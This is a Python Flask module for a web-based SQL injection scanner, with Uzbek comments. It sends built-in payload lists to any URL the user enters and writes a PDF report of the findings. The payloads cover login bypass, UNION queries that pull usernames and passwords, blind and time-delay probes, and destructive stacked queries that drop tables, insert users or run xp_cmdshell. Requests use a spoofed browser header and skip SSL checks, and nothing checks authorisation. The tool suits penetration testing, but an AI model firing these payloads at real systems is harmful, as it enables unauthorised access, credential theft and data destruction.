"""
SQL INJECTION SCANNER
Real sayt va serverlarni SQL Injection zaifliklariga tekshirish.
"""

from flask import Blueprint, render_template, jsonify, request, Response
from models.database import db, AttackLog
from waf.engine import WAFEngine
from datetime import datetime
import requests as http_requests
from urllib.parse import urlparse, urlencode, parse_qs
import json
import time
import uuid
import urllib3

# SSL ogohlantirish o'chirish (test uchun)
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

scanner_bp = Blueprint('scanner', __name__)
waf = WAFEngine()

# Scan tarixi (xotirada)
scan_history = []

# Real brauzer kabi User-Agent va headerlar
DEFAULT_HEADERS = {
    'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
    'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8',
    'Accept-Language': 'en-US,en;q=0.5',
    'Accept-Encoding': 'gzip, deflate',
    'Connection': 'keep-alive',
    'Upgrade-Insecure-Requests': '1',
}

# ============================================================
# HUJUM PAYLOAD'LARI
# ============================================================

PAYLOADS = {
    'quick': [
        ("' OR '1'='1' --", "Classic SQL Injection", "high"),
        ("admin' --", "Authentication Bypass", "high"),
        ("' OR 1=1 #", "Classic SQL Injection", "high"),
        ("' UNION SELECT NULL,NULL,NULL --", "Union-based Injection", "critical"),
        ("' AND SLEEP(3) --", "Time-based Blind", "critical"),
        ("'; DROP TABLE test --", "Stacked Query", "critical"),
    ],
    'full': [
        # Classic
        ("' OR '1'='1' --", "Classic SQL Injection", "high"),
        ("' OR '1'='1'/*", "Classic SQL Injection", "high"),
        ("' OR 1=1 --", "Classic SQL Injection", "high"),
        ("admin' --", "Authentication Bypass", "high"),
        ("' OR 'x'='x", "Classic SQL Injection", "high"),
        ("') OR ('1'='1", "Classic SQL Injection", "high"),
        ("' OR ''='", "Classic SQL Injection", "medium"),
        # Union
        ("' UNION SELECT NULL --", "Union-based Injection", "critical"),
        ("' UNION SELECT NULL,NULL --", "Union-based Injection", "critical"),
        ("' UNION SELECT NULL,NULL,NULL --", "Union-based Injection", "critical"),
        ("' UNION SELECT username,password FROM users --", "Union-based Injection", "critical"),
        ("' UNION ALL SELECT 1,2,3,4,5 --", "Union-based Injection", "critical"),
        ("' UNION SELECT table_name FROM information_schema.tables --", "Information Gathering", "critical"),
        # Boolean Blind
        ("' AND 1=1 --", "Boolean-based Blind", "medium"),
        ("' AND 1=2 --", "Boolean-based Blind", "medium"),
        ("' AND SUBSTRING(@@version,1,1)='5' --", "Boolean-based Blind", "high"),
        ("' AND (SELECT COUNT(*) FROM users)>0 --", "Boolean-based Blind", "high"),
        # Time-based
        ("' AND SLEEP(3) --", "Time-based Blind", "critical"),
        ("'; WAITFOR DELAY '0:0:3' --", "Time-based Blind", "critical"),
        ("' AND BENCHMARK(5000000,SHA1('test')) --", "Time-based Blind", "critical"),
        # Error-based
        ("' AND EXTRACTVALUE(1,CONCAT(0x7e,version())) --", "Error-based Injection", "high"),
        ("' AND UPDATEXML(1,CONCAT(0x7e,version()),1) --", "Error-based Injection", "high"),
        # Stacked
        ("'; DROP TABLE test --", "Stacked Query", "critical"),
        ("'; INSERT INTO users VALUES('hack','hack') --", "Stacked Query", "critical"),
        # Advanced
        ("' OR EXISTS(SELECT 1 FROM users) --", "Classic SQL Injection", "high"),
        ("1; EXEC xp_cmdshell('whoami')", "OS Command Injection", "critical"),
    ],
    'auth': [
        ("' OR '1'='1' --", "Auth Bypass (OR)", "high"),
        ("admin' --", "Auth Bypass (Admin)", "high"),
        ("admin'/*", "Auth Bypass (Comment)", "high"),
        ("' OR 'a'='a", "Auth Bypass (String)", "high"),
        ("') OR ('1'='1", "Auth Bypass (Bracket)", "high"),
        ("admin' OR '1'='1' --", "Auth Bypass (Admin+OR)", "high"),
        ("' OR 1=1 #", "Auth Bypass (Hash)", "high"),
        ("'=\"or", "Auth Bypass (Equals)", "medium"),
        ("admin'--", "Auth Bypass (No Space)", "high"),
        ("' OR 1=1 LIMIT 1 --", "Auth Bypass (Limit)", "high"),
    ],
    'union': [
        ("' UNION SELECT NULL --", "Union NULL 1", "critical"),
        ("' UNION SELECT NULL,NULL --", "Union NULL 2", "critical"),
        ("' UNION SELECT NULL,NULL,NULL --", "Union NULL 3", "critical"),
        ("' UNION SELECT NULL,NULL,NULL,NULL --", "Union NULL 4", "critical"),
        ("' UNION SELECT NULL,NULL,NULL,NULL,NULL --", "Union NULL 5", "critical"),
        ("' UNION SELECT 1,2,3 --", "Union Numbers", "critical"),
        ("' UNION ALL SELECT 1,@@version,3 --", "Union Version", "critical"),
        ("' UNION SELECT username,password,3 FROM users --", "Union Users", "critical"),
        ("' UNION SELECT table_name,2,3 FROM information_schema.tables --", "Union Tables", "critical"),
        ("' UNION SELECT column_name,2,3 FROM information_schema.columns --", "Union Columns", "critical"),
    ],
    'blind': [
        ("' AND 1=1 --", "Boolean True", "medium"),
        ("' AND 1=2 --", "Boolean False", "medium"),
        ("' AND SUBSTRING(database(),1,1)='a' --", "Blind DB Name", "high"),
        ("' AND ASCII(SUBSTR(database(),1,1))>64 --", "Blind ASCII", "high"),
        ("' AND (SELECT COUNT(*) FROM information_schema.tables)>0 --", "Blind Count", "high"),
        ("' AND SLEEP(3) --", "Time Sleep", "critical"),
        ("'; WAITFOR DELAY '0:0:3' --", "Time Waitfor", "critical"),
        ("' AND IF(1=1,SLEEP(3),0) --", "Time IF", "critical"),
        ("' AND (SELECT CASE WHEN (1=1) THEN SLEEP(3) ELSE 0 END) --", "Time CASE", "critical"),
        ("' OR SLEEP(3)=0 --", "Time OR", "critical"),
    ],
}


def detect_vulnerability(response, payload, original_response=None, start_time=None):
    """
    Javobni tahlil qilib zaiflik borligini aniqlash.
    
    Usullar:
    1. Response body'da SQL xatolik xabarlari bor-yo'qligini tekshirish
    2. Response vaqtini tahlil qilish (time-based)
    3. Response farqini tahlil qilish (boolean-based)
    4. Status code farqini tekshirish
    5. Redirect va boshqa anomaliyalar
    """
    indicators = {
        'vulnerable': False,
        'details': '',
        'evidence': []
    }

    response_text = response.text.lower() if response.text else ''
    elapsed = response.elapsed.total_seconds()

    # 1. SQL Error messages (kengaytirilgan)
    sql_errors = [
        # MySQL
        'sql syntax', 'mysql_fetch', 'you have an error in your sql',
        'warning: mysql', 'mysql_num_rows', 'mysql_result',
        'supplied argument is not a valid mysql',
        # MSSQL
        'unclosed quotation mark', 'microsoft ole db',
        'odbc sql server driver', 'mssql_query',
        'microsoft sql native client error',
        # PostgreSQL
        'pg_query', 'pg_exec', 'syntax error at or near',
        'unterminated string', 'invalid input syntax',
        # SQLite
        'sqlite3.operationalerror', 'sqlite_error',
        'unable to prepare statement', 'near "',
        'unrecognized token',
        # Oracle
        'oracle error', 'ora-', 'quoted string not properly terminated',
        'sql command not properly ended',
        # Generic
        'sqlstate', 'db2 sql error', 'invalid query',
        'operationalerror', 'programmingerror', 'integrityerror',
        'database error', 'sql error', 'syntax error',
        'fatal error', 'server error in',
        'warning:', 'mysql_connect',
        # Framework errors
        'django.db.utils', 'sqlalchemy.exc',
        'activerecord::statementinvalid',
        'pdo::__construct', 'pdoexception',
        'jdbc.sqlerror', 'hibernateexception',
    ]

    for error in sql_errors:
        if error in response_text:
            indicators['vulnerable'] = True
            indicators['details'] = f"SQL xatolik xabari: '{error}'"
            indicators['evidence'].append(f"Error: {error}")
            return indicators

    # 2. Time-based detection (kengaytirilgan)
    time_keywords = ['sleep', 'waitfor', 'benchmark', 'pg_sleep', 'delay']
    is_time_payload = any(kw in payload.lower() for kw in time_keywords)
    
    if is_time_payload:
        # Original response vaqtini hisobga olish
        base_time = 0
        if original_response:
            base_time = original_response.elapsed.total_seconds()
        
        # Agar javob kutilgan vaqtdan 2+ sekund ko'p kechiksa
        time_diff = elapsed - base_time
        if time_diff >= 2.0:
            indicators['vulnerable'] = True
            indicators['details'] = f"Time-based: +{time_diff:.1f}s kechikish (base: {base_time:.1f}s)"
            indicators['evidence'].append(f"Time diff: {time_diff:.1f}s")
            return indicators

    # 3. Authentication bypass detection (kengaytirilgan)
    if original_response:
        orig_text = original_response.text.lower() if original_response.text else ''
        
        # Login muvaffaqiyatli bo'lganini ko'rsatadigan so'zlar
        success_indicators = [
            'success', 'welcome', 'dashboard', 'profile', 'account',
            'xush kelibsiz', 'logout', 'sign out', 'chiqish',
            'my account', 'cabinet', 'panel', 'home page'
        ]
        # Login muvaffaqiyatsiz bo'lganini ko'rsatadigan so'zlar
        failure_indicators = [
            'error', 'invalid', 'incorrect', 'failed', 'wrong',
            'noto\'g\'ri', 'xato', 'denied', 'unauthorized'
        ]

        orig_is_failure = any(f in orig_text for f in failure_indicators)
        curr_is_success = any(s in response_text for s in success_indicators)
        
        if orig_is_failure and curr_is_success:
            indicators['vulnerable'] = True
            indicators['details'] = "Auth bypass: hujum bilan login muvaffaqiyatli"
            indicators['evidence'].append("Login bypassed")
            return indicators

        # Redirect farqi (login muvaffaqiyatli bo'lganda boshqa sahifaga yo'naltirish)
        if (original_response.status_code == response.status_code == 302 or
            original_response.status_code == response.status_code == 301):
            orig_location = original_response.headers.get('Location', '')
            curr_location = response.headers.get('Location', '')
            if orig_location != curr_location and curr_location:
                if any(s in curr_location.lower() for s in ['dashboard', 'home', 'panel', 'profile', 'cabinet']):
                    indicators['vulnerable'] = True
                    indicators['details'] = f"Auth bypass: redirect to {curr_location}"
                    return indicators

    # 4. Content length / body farqi (boolean-based, kengaytirilgan)
    if original_response:
        orig_len = len(original_response.text) if original_response.text else 0
        curr_len = len(response.text) if response.text else 0
        len_diff = abs(curr_len - orig_len)
        
        # UNION hujumida ko'p ma'lumot qaytadi
        if "union" in payload.lower() and len_diff > 100:
            indicators['vulnerable'] = True
            indicators['details'] = f"UNION natijasi: +{len_diff} bytes qo'shimcha ma'lumot"
            indicators['evidence'].append(f"Content diff: {len_diff} bytes")
            return indicators
        
        # Boolean-based: true va false shartlar farqi
        if "and 1=1" in payload.lower() or "or 1=1" in payload.lower():
            # True shart — original bilan bir xil yoki ko'proq
            pass  # keyingi AND 1=2 bilan solishtiriladi
        
        if "and 1=2" in payload.lower():
            # False shart — original dan farqli bo'lishi kerak
            if len_diff > 50:
                indicators['vulnerable'] = True
                indicators['details'] = f"Boolean blind: true/false farqi {len_diff} bytes"
                return indicators

    # 5. Status code anomaliyalar
    if response.status_code == 500:
        indicators['vulnerable'] = True
        indicators['details'] = f"HTTP 500 Internal Server Error (SQL xatolik)"
        indicators['evidence'].append("HTTP 500")
        return indicators

    # Status code farqi
    if original_response:
        if original_response.status_code != response.status_code:
            # 200 → 302 (redirect) yoki 403 → 200 farqi
            if response.status_code == 200 and original_response.status_code in [401, 403]:
                indicators['vulnerable'] = True
                indicators['details'] = f"Status code bypass: {original_response.status_code} → {response.status_code}"
                return indicators

    # 6. Response body'da ma'lumotlar bazasi info bor-yo'qligini tekshirish
    db_info_patterns = [
        'information_schema', 'mysql.user', 'pg_catalog',
        'sqlite_master', 'sys.objects', 'dba_tables',
        'root@localhost', 'admin@localhost',
    ]
    for pattern in db_info_patterns:
        if pattern in response_text and (not original_response or pattern not in original_response.text.lower()):
            indicators['vulnerable'] = True
            indicators['details'] = f"DB info leakage: '{pattern}' topildi"
            return indicators

    return indicators


@scanner_bp.route('/')
def index():
    return render_template('scanner/index.html')


@scanner_bp.route('/api/scan', methods=['POST'])
def run_scan():
    """SSE (Server-Sent Events) orqali real-time scan"""
    data = request.get_json()
    target_url = data.get('url', '')
    scan_type = data.get('scan_type', 'quick')
    method = data.get('method', 'POST')
    params_text = data.get('params', '')

    # Parametrlarni parse qilish
    params = {}
    for line in params_text.strip().split('\n'):
        if '=' in line:
            key, value = line.split('=', 1)
            params[key.strip()] = value.strip()

    payloads = PAYLOADS.get(scan_type, PAYLOADS['quick'])

    def generate():
        results = []
        total = len(payloads)

        # Session yaratish (cookie va redirect boshqaruvi)
        session = http_requests.Session()
        session.headers.update(DEFAULT_HEADERS)
        session.verify = False  # SSL tekshirishni o'chirish (test uchun)
        session.max_redirects = 5

        # Avval sahifaga GET so'rov — cookie va CSRF token olish
        try:
            init_resp = session.get(target_url, timeout=10, allow_redirects=True)
            yield f"data: {json.dumps({'type': 'progress', 'percent': 0, 'message': f'Target: {target_url} (HTTP {init_resp.status_code})'})}\n\n"
        except Exception as e:
            yield f"data: {json.dumps({'type': 'error', 'message': f'Ulanish xatosi: {str(e)[:80]}'})}\n\n"
            yield f"data: {json.dumps({'type': 'complete', 'total': 0, 'vulnerabilities': 0})}\n\n"
            return

        # Original response olish (taqqoslash uchun baseline)
        original_response = None
        try:
            if method == 'POST':
                original_response = session.post(target_url, data=params, timeout=10, allow_redirects=True)
            else:
                original_response = session.get(target_url, params=params, timeout=10, allow_redirects=True)
            yield f"data: {json.dumps({'type': 'progress', 'percent': 2, 'message': f'Baseline: {len(original_response.text)} bytes, {original_response.elapsed.total_seconds():.2f}s'})}\n\n"
        except Exception as e:
            yield f"data: {json.dumps({'type': 'progress', 'percent': 2, 'message': f'Baseline olishda xato: {str(e)[:50]}'})}\n\n"

        for i, (payload, attack_type, severity) in enumerate(payloads):
            percent = int(((i + 1) / total) * 100)
            yield f"data: {json.dumps({'type': 'progress', 'percent': percent, 'message': f'[{i+1}/{total}] {attack_type}: {payload[:35]}...'})}\n\n"

            # Payload ni har bir parametrga alohida qo'yib ko'rish
            test_params = params.copy()
            if test_params:
                first_key = list(test_params.keys())[0]
                test_params[first_key] = payload
            else:
                test_params = {'q': payload, 'search': payload, 'id': payload}

            result = {
                'payload': payload,
                'attack_type': attack_type,
                'severity': severity,
                'vulnerable': False,
                'details': 'Xavfsiz',
                'response_code': 0,
                'response_time': 0,
            }

            try:
                if method == 'POST':
                    resp = session.post(target_url, data=test_params, timeout=12, allow_redirects=True)
                else:
                    resp = session.get(target_url, params=test_params, timeout=12, allow_redirects=True)

                result['response_code'] = resp.status_code
                result['response_time'] = round(resp.elapsed.total_seconds(), 2)

                # Zaiflikni aniqlash
                vuln_check = detect_vulnerability(resp, payload, original_response)
                if vuln_check['vulnerable']:
                    result['vulnerable'] = True
                    result['details'] = vuln_check['details']

            except http_requests.exceptions.Timeout:
                result['response_time'] = 12
                # Timeout — time-based payload bo'lsa, zaiflik belgisi
                time_keywords = ['sleep', 'waitfor', 'benchmark', 'pg_sleep', 'delay']
                if any(kw in payload.lower() for kw in time_keywords):
                    result['vulnerable'] = True
                    result['details'] = 'Timeout (12s) — time-based injection'
                else:
                    result['details'] = 'Request timeout (server sekin)'
            except http_requests.exceptions.SSLError:
                result['details'] = 'SSL xatolik'
            except http_requests.exceptions.ConnectionError:
                result['details'] = 'Ulanish rad etildi'
            except Exception as e:
                result['details'] = f'Xatolik: {str(e)[:60]}'

            results.append(result)
            yield f"data: {json.dumps({'type': 'result', **result})}\n\n"
            
            # Real saytlar uchun rate limiting (juda tez yubormaslik)
            time.sleep(0.5)

        # Yakuniy natija
        vulns = sum(1 for r in results if r['vulnerable'])
        
        # Tarixga saqlash
        scan_record = {
            'id': str(uuid.uuid4()),
            'timestamp': datetime.utcnow().isoformat(),
            'url': target_url,
            'scan_type': scan_type,
            'method': method,
            'total_tests': len(results),
            'vulnerabilities': vulns,
            'results': results
        }
        scan_history.append(scan_record)

        # Bazaga ham saqlash
        if vulns > 0:
            for r in results:
                if r['vulnerable']:
                    log = AttackLog(
                        ip_address='scanner',
                        attack_type=r['attack_type'],
                        payload=r['payload'],
                        endpoint=target_url,
                        blocked=False,
                        severity=r['severity'],
                        user_agent='SQL Injection Scanner'
                    )
                    db.session.add(log)
            try:
                db.session.commit()
            except Exception:
                db.session.rollback()

        yield f"data: {json.dumps({'type': 'complete', 'total': len(results), 'vulnerabilities': vulns})}\n\n"

    return Response(generate(), mimetype='text/event-stream')


@scanner_bp.route('/api/history')
def get_history():
    """Scan tarixi"""
    return jsonify({
        'history': [{
            'id': s['id'],
            'timestamp': s['timestamp'],
            'url': s['url'],
            'scan_type': s['scan_type'],
            'total_tests': s['total_tests'],
            'vulnerabilities': s['vulnerabilities']
        } for s in reversed(scan_history[-20:])]
    })


@scanner_bp.route('/api/report', methods=['POST'])
def generate_report():
    """PDF hisobot yaratish"""
    try:
        from fpdf import FPDF
    except ImportError:
        return jsonify({'error': 'fpdf2 o\'rnatilmagan! pip install fpdf2'}), 500

    def safe_text(text):
        """Unicode belgilarni ASCII ga almashtirish (Helvetica uchun)"""
        if not text:
            return ''
        text = str(text)
        replacements = {
            '\u2014': '-', '\u2013': '-',
            '\u2018': "'", '\u2019': "'",
            '\u201c': '"', '\u201d': '"',
            '\u2026': '...', '\u2022': '*',
            '\u00a0': ' ', '\u200b': '',
            '\u2028': ' ', '\u2029': ' ',
            '\u00ab': '<<', '\u00bb': '>>',
        }
        for char, repl in replacements.items():
            text = text.replace(char, repl)
        text = text.encode('latin-1', errors='replace').decode('latin-1')
        return text

    try:
        data = request.get_json()
        if not data:
            return jsonify({'error': 'Ma\'lumot yo\'q'}), 400

        results = data.get('results', [])
        target_url = data.get('url', 'N/A')
        total = len(results)
        vulns = sum(1 for r in results if r.get('vulnerable'))
        safe = total - vulns

        # PDF yaratish
        pdf = FPDF()
        pdf.set_auto_page_break(auto=True, margin=15)

        # 1-sahifa: Muqova
        pdf.add_page()
        pdf.set_fill_color(15, 23, 42)
        pdf.rect(0, 0, 210, 297, 'F')
        pdf.set_font('Helvetica', 'B', 28)
        pdf.set_text_color(0, 180, 220)
        pdf.ln(50)
        pdf.cell(0, 15, 'SQL INJECTION', align='C', new_x="LMARGIN", new_y="NEXT")
        pdf.cell(0, 15, 'VULNERABILITY REPORT', align='C', new_x="LMARGIN", new_y="NEXT")
        pdf.ln(10)
        pdf.set_font('Helvetica', '', 14)
        pdf.set_text_color(180, 180, 180)
        pdf.cell(0, 8, 'SQL Injection Zaiflik Hisoboti', align='C', new_x="LMARGIN", new_y="NEXT")
        pdf.ln(20)
        pdf.set_font('Helvetica', '', 11)
        pdf.set_text_color(140, 140, 140)
        pdf.cell(0, 7, safe_text(f'Target: {target_url}'), align='C', new_x="LMARGIN", new_y="NEXT")
        pdf.cell(0, 7, safe_text(f'Sana: {datetime.now().strftime("%Y-%m-%d %H:%M:%S")}'), align='C', new_x="LMARGIN", new_y="NEXT")
        pdf.cell(0, 7, 'Scanner: SQL Injection Shield v1.0', align='C', new_x="LMARGIN", new_y="NEXT")
        pdf.ln(30)
        pdf.set_draw_color(0, 180, 220)
        pdf.line(30, pdf.get_y(), 180, pdf.get_y())
        pdf.ln(15)
        pdf.set_font('Helvetica', 'B', 16)
        pdf.set_text_color(255, 255, 255)
        pdf.cell(0, 10, 'XULOSA', align='C', new_x="LMARGIN", new_y="NEXT")
        pdf.ln(5)

        # Xulosa raqamlari
        pdf.set_font('Helvetica', 'B', 36)
        col_w = 60
        pdf.set_x(15)
        pdf.set_text_color(0, 180, 220)
        pdf.cell(col_w, 20, str(total), align='C')
        pdf.set_text_color(255, 0, 85) if vulns > 0 else pdf.set_text_color(0, 200, 100)
        pdf.cell(col_w, 20, str(vulns), align='C')
        pdf.set_text_color(0, 200, 100)
        pdf.cell(col_w, 20, str(safe), align='C', new_x="LMARGIN", new_y="NEXT")
        pdf.set_font('Helvetica', '', 10)
        pdf.set_text_color(140, 140, 140)
        pdf.set_x(15)
        pdf.cell(col_w, 6, 'Jami Testlar', align='C')
        pdf.cell(col_w, 6, 'Zaifliklar', align='C')
        pdf.cell(col_w, 6, 'Xavfsiz', align='C', new_x="LMARGIN", new_y="NEXT")

        # 2-sahifa: Natijalar jadvali
        pdf.add_page()
        pdf.set_fill_color(15, 23, 42)
        pdf.rect(0, 0, 210, 297, 'F')
        pdf.set_font('Helvetica', 'B', 16)
        pdf.set_text_color(0, 180, 220)
        pdf.cell(0, 12, 'BATAFSIL NATIJALAR', align='L', new_x="LMARGIN", new_y="NEXT")
        pdf.ln(3)

        # Jadval sarlavhasi
        pdf.set_font('Helvetica', 'B', 9)
        pdf.set_fill_color(20, 30, 60)
        pdf.set_text_color(0, 180, 220)
        pdf.cell(8, 8, '#', border=1, align='C', fill=True)
        pdf.cell(55, 8, 'Payload', border=1, align='C', fill=True)
        pdf.cell(15, 8, 'Holat', border=1, align='C', fill=True)
        pdf.cell(45, 8, 'Hujum Turi', border=1, align='C', fill=True)
        pdf.cell(18, 8, 'Daraja', border=1, align='C', fill=True)
        pdf.cell(40, 8, 'Tafsilot', border=1, align='C', fill=True, new_x="LMARGIN", new_y="NEXT")

        # Jadval satrlari
        pdf.set_font('Helvetica', '', 8)
        for i, r in enumerate(results):
            if pdf.get_y() > 265:
                pdf.add_page()
                pdf.set_fill_color(15, 23, 42)
                pdf.rect(0, 0, 210, 297, 'F')

            if r.get('vulnerable'):
                pdf.set_fill_color(40, 15, 20)
                pdf.set_text_color(255, 100, 100)
            else:
                pdf.set_fill_color(15, 30, 20)
                pdf.set_text_color(100, 220, 150)

            payload_short = safe_text(str(r.get('payload', ''))[:28])
            details_short = safe_text(str(r.get('details', '-'))[:22])
            status = 'ZAIF' if r.get('vulnerable') else 'OK'
            severity = str(r.get('severity', '-')).upper()[:6]

            pdf.cell(8, 7, str(i+1), border=1, align='C', fill=True)
            pdf.cell(55, 7, payload_short, border=1, fill=True)
            pdf.cell(15, 7, status, border=1, align='C', fill=True)
            pdf.cell(45, 7, safe_text(str(r.get('attack_type', '-'))[:24]), border=1, fill=True)
            pdf.cell(18, 7, severity, border=1, align='C', fill=True)
            pdf.cell(40, 7, details_short, border=1, fill=True, new_x="LMARGIN", new_y="NEXT")

        # 3-sahifa: Tavsiyalar
        pdf.add_page()
        pdf.set_fill_color(15, 23, 42)
        pdf.rect(0, 0, 210, 297, 'F')
        pdf.set_font('Helvetica', 'B', 16)
        pdf.set_text_color(0, 200, 100)
        pdf.cell(0, 12, 'TAVSIYALAR', align='L', new_x="LMARGIN", new_y="NEXT")
        pdf.ln(5)

        recommendations = [
            ("1. Parameterized Queries", "Barcha SQL so'rovlarni parameterized ga o'tkazing."),
            ("2. Input Validation", "Kiritilgan ma'lumotlarni tekshiring."),
            ("3. WAF o'rnatish", "Web Application Firewall o'rnating."),
            ("4. Xatolik xabarlarini yashirish", "Production da SQL xatolarni ko'rsatmang."),
            ("5. Least Privilege", "DB foydalanuvchiga minimal huquq bering."),
            ("6. Monitoring", "Barcha so'rovlarni loglang."),
            ("7. Yangilash", "Dasturiy ta'minotni doim yangilab turing."),
        ]

        for title, desc in recommendations:
            pdf.set_text_color(0, 180, 220)
            pdf.set_font('Helvetica', 'B', 11)
            pdf.cell(0, 8, safe_text(title), new_x="LMARGIN", new_y="NEXT")
            pdf.set_text_color(180, 180, 180)
            pdf.set_font('Helvetica', '', 9)
            pdf.cell(0, 6, safe_text(f'   {desc}'), new_x="LMARGIN", new_y="NEXT")
            pdf.ln(3)

        # Footer
        pdf.ln(10)
        pdf.set_draw_color(0, 180, 220)
        pdf.line(30, pdf.get_y(), 180, pdf.get_y())
        pdf.ln(8)
        pdf.set_font('Helvetica', '', 9)
        pdf.set_text_color(100, 100, 100)
        pdf.cell(0, 6, 'Generated by SQL Injection Shield', align='C', new_x="LMARGIN", new_y="NEXT")

        # PDF qaytarish
        pdf_output = pdf.output()

        return Response(
            bytes(pdf_output),
            mimetype='application/pdf',
            headers={
                'Content-Disposition': 'attachment; filename=sql_injection_report.pdf',
                'Content-Type': 'application/pdf'
            }
        )

    except Exception as e:
        return jsonify({'error': f'PDF yaratishda xatolik: {str(e)}'}), 500
